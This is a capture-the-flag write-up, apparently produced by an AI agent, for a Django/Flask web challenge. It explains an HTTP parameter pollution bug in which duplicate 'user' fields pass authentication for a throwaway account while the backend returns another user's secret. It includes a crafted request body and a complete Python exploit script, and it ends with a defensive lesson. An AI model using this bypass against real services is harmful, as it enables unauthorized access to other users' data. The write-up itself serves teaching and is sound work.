# If n00bcak could dream — Web (100 pts)

**Flag:** `grey{The fault, dear n00bcak, is not in our stars, but in our compatibility...}`

## Challenge

**Remote:** `http://challs.nusgreyhats.org:33067`

> If n00bcak could dream, would he be dreaming about AI models? Free flags? Or the next
> post-quantum cryptographic algorithm? Who knows...

A single web service with registration, login, and a "dream" store. The flag is kept as
user `n00bcak`'s dream on the backend.

## Recon

Handout: `dist-if_n00bcak_could_dream.zip` — a two-tier Python web app running under
Docker Compose:

```
dist-if_n00bcak_could_dream/
├── compose.yml
├── Dockerfile
├── flask_app.py          # internal Flask backend  (127.0.0.1:5000)
├── gateway/
│   ├── __init__.py
│   ├── settings.py
│   ├── urls.py
│   └── views.py          # Django frontend gateway (:8000)
├── manage.py
└── requirements.txt
```

**Flask backend (`flask_app.py`)** — a simple key/value dream store. Its `GET /dream`
endpoint returns `DREAMS[user]` for whichever `user` query-parameter it receives. The
real flag lives under `n00bcak`; the source ships a placeholder:

```python
DREAMS = {'n00bcak': 'grey{fake_flag_for_testing}'}
```

**Django gateway (`gateway/views.py`)** — exposes `/register/`, `/login/`, `/logout/`,
and `/dream/`. The interesting path is the **unauthenticated `POST /dream/`** branch:

```python
# line 122-127 — unauthenticated POST branch
user, password = credentials(request)          # reads Django request.POST
stored = USERS.get(user)
if stored and password_ok(password, stored):
    notice = save_dream(user, ...)
    res = requests.get(
        f"{settings.BACKEND_URL}/dream",
        params=decode_body(request.body),      # re-parses the raw body
        timeout=2,
    )
```

`credentials()` extracts the username via `request.POST.get("user")`.
`decode_body()` re-parses the raw body into a Werkzeug `MultiDict`:

```python
def decode_body(body):
    return MultiDict(parse_qsl(body.decode()))
```

That `MultiDict` is then passed directly as `params=` to `requests.get()`, which
internally calls `.to_dict(flat=False)` / `urllib.parse.urlencode` on it.

## Vulnerability / key insight

**HTTP Parameter Pollution — Django `QueryDict` vs. Werkzeug `MultiDict` last-vs-first semantics.**

When a form body contains a **duplicate key** (`user=A&user=B`), different parsers pick
different values:

| Parser | Behaviour on duplicate key | Value returned |
|--------|---------------------------|----------------|
| Django `QueryDict.get(key)` | returns the **last** value | `B` |
| Werkzeug `MultiDict.get(key)` (or `.to_dict()`) | returns the **first** value | `A` |

This is a classic **HTTP Parameter Pollution (HPP)** differential: two components in
the same request pipeline interpret the same raw body differently depending on which
copy of a repeated key each parser favours.

**Why it matters here.** The Django gateway uses `request.POST.get("user")` (last
duplicate) for credential validation, and then re-parses the raw `request.body` with
a Werkzeug `MultiDict` to build the upstream `GET /dream` query string (`requests`
calls `.items()` / `urlencode` on the dict, which yields the **first** value).

Consequence: if you send

```
user=n00bcak&user=alice&password=alice_pw&text=anything
```

- Django sees `user = alice` → validates against `alice`'s stored password (passes).
- Werkzeug `MultiDict` encodes `user = n00bcak` → the upstream Flask `GET /dream?user=n00bcak` returns `n00bcak`'s flag.

The gateway **authenticates** the request as `alice` while **fetching** `n00bcak`'s data. No session cookie is needed; the whole exploit is one unauthenticated POST.

## Exploitation

### Step 1 — Register a throwaway account

The exploit needs a real credential pair that passes the Django `password_ok` check.
Register a fresh random user via `POST /register/` (no authentication required).

### Step 2 — Craft the poisoned POST body

Build a URL-encoded body where `user` appears **twice**: `n00bcak` first (Werkzeug
picks this for the upstream query), then the throwaway username second (Django picks
this for authentication):

```
user=n00bcak&user=<throwaway>&password=<throwaway_pw>&text=<nonce>
```

### Step 3 — Send the unauthenticated POST to `/dream/`

No session cookie. Django validates `<throwaway>/<throwaway_pw>` (last `user`),
saves a dream for `<throwaway>`, then calls:

```python
requests.get(BACKEND_URL + "/dream", params=decode_body(request.body))
# ⟹ GET http://127.0.0.1:5000/dream?user=n00bcak&user=<throwaway>&…
```

Flask's Werkzeug `request.args.get("user")` also returns the **first** value →
`n00bcak`. The flag comes back in the JSON and is rendered in the `<pre>` block.

### Final solve script

```python
#!/usr/bin/env python3
# solve/attempt-codex-01/solve.py
import argparse, html, http.cookiejar, os, re, secrets, sys
import urllib.error, urllib.parse, urllib.request

FLAG_RE = re.compile(r"grey\{.*\}", re.DOTALL)

def post_form(opener, url, fields):
    body = urllib.parse.urlencode(fields).encode()
    req = urllib.request.Request(
        url, data=body,
        headers={"Content-Type": "application/x-www-form-urlencoded"},
        method="POST",
    )
    with opener.open(req, timeout=8) as res:
        return res.read().decode("utf-8", "replace")

def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("base", nargs="?", default="http://challs.nusgreyhats.org:33067")
    parser.add_argument("--nonce", default=os.environ.get("VERIFY_NONCE") or secrets.token_hex(8))
    args = parser.parse_args()

    base = args.base.rstrip("/")
    username = "codex_" + secrets.token_hex(8)
    password = secrets.token_urlsafe(18)

    jar = http.cookiejar.CookieJar()
    authed = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))
    post_form(authed, base + "/register/", {"user": username, "password": password})

    # Craft poisoned body: n00bcak first (Werkzeug picks first → Flask fetches n00bcak)
    #                      throwaway second (Django picks last → auth passes)
    exploit_fields = [
        ("user", "n00bcak"),
        ("user", username),
        ("password", password),
        ("text", "nonce:" + args.nonce),
    ]
    body = urllib.parse.urlencode(exploit_fields).encode()
    req = urllib.request.Request(
        base + "/dream/", data=body,
        headers={"Content-Type": "application/x-www-form-urlencoded"},
        method="POST",
    )
    unauth = urllib.request.build_opener()
    try:
        with unauth.open(req, timeout=8) as res:
            page = res.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        page = exc.read().decode("utf-8", "replace")
        raise SystemExit(f"exploit POST failed: HTTP {exc.code}\n{page[:1000]}")

    match = re.search(r"<pre>(.*?)</pre>", page, re.DOTALL)
    if not match:
        raise SystemExit("no dream <pre> found in response\n" + page[:1000])

    dream = html.unescape(match.group(1)).strip()
    flag_match = FLAG_RE.fullmatch(dream)
    if not flag_match:
        raise SystemExit(f"dream did not match flag format: {dream!r}")

    print(f"NONCE={args.nonce}")
    print(f"FLAG={dream}")
    return 0

if __name__ == "__main__":
    sys.exit(main())
```

## Flag + lesson

`grey{The fault, dear n00bcak, is not in our stars, but in our compatibility...}`

The flag title quotes Shakespeare but the real pun is parser **compatibility**: two
libraries in the same pipeline disagreed on which copy of a duplicate HTTP parameter
to surface. Django's `QueryDict.get()` returns the **last** occurrence; Werkzeug's
`MultiDict.get()` (and by extension `requests` when it encodes a `MultiDict` as query
params) returns the **first**. Anytime an application validates a parameter with one
parser then forwards the raw body (or re-parses it) with a different parser, an
attacker can wedge an HPP payload between the two readings. The defence is simple: do
not re-parse the raw body downstream; extract the validated value from the first parse
and pass it explicitly to any backend call.
